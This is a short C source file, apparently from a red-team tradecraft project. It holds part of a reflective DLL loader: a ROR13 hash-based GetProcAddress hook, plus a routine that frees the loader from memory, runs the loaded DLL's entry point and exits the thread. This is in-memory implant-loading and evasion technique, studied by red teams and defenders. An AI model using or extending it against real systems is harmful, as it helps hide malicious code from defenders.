#include <windows.h>
#include "tcg.h"

WINBASEAPI DECLSPEC_NORETURN VOID WINAPI KERNEL32$ExitThread (DWORD dwExitCode);
WINBASEAPI WINBOOL WINAPI KERNEL32$VirtualFree (LPVOID lpAddress, SIZE_T dwSize, DWORD dwFreeType);

FARPROC WINAPI _GetProcAddress( HMODULE hModule, LPCSTR lpProcName ) {
    if ((ULONG_PTR)lpProcName >> 16 == 0) {
        return GetProcAddress( hModule, lpProcName );
    }

    FARPROC result = __resolve_hook( ror13hash( lpProcName ) );

    if (result != NULL) {
        return result;
    }

    return GetProcAddress( hModule, lpProcName );
}

/* https://tradecraftgarden.org/simplefree.html */
void FreeAndRun(char * loader, char * dllEntry, char * dllBase) {
    /* free our loader */
    KERNEL32$VirtualFree(loader, 0, MEM_RELEASE);

    /* call the entry point of our Reflective DLL */
    ((DLLMAIN_FUNC)dllEntry)((HINSTANCE)dllBase, DLL_PROCESS_ATTACH, NULL);

    /* exit the current thread.. else... we return to our free'd() memory and we don't want that. */
    KERNEL32$ExitThread(0);
}

void go( IMPORTFUNCS* funcs ) { funcs->GetProcAddress = _GetProcAddress; }
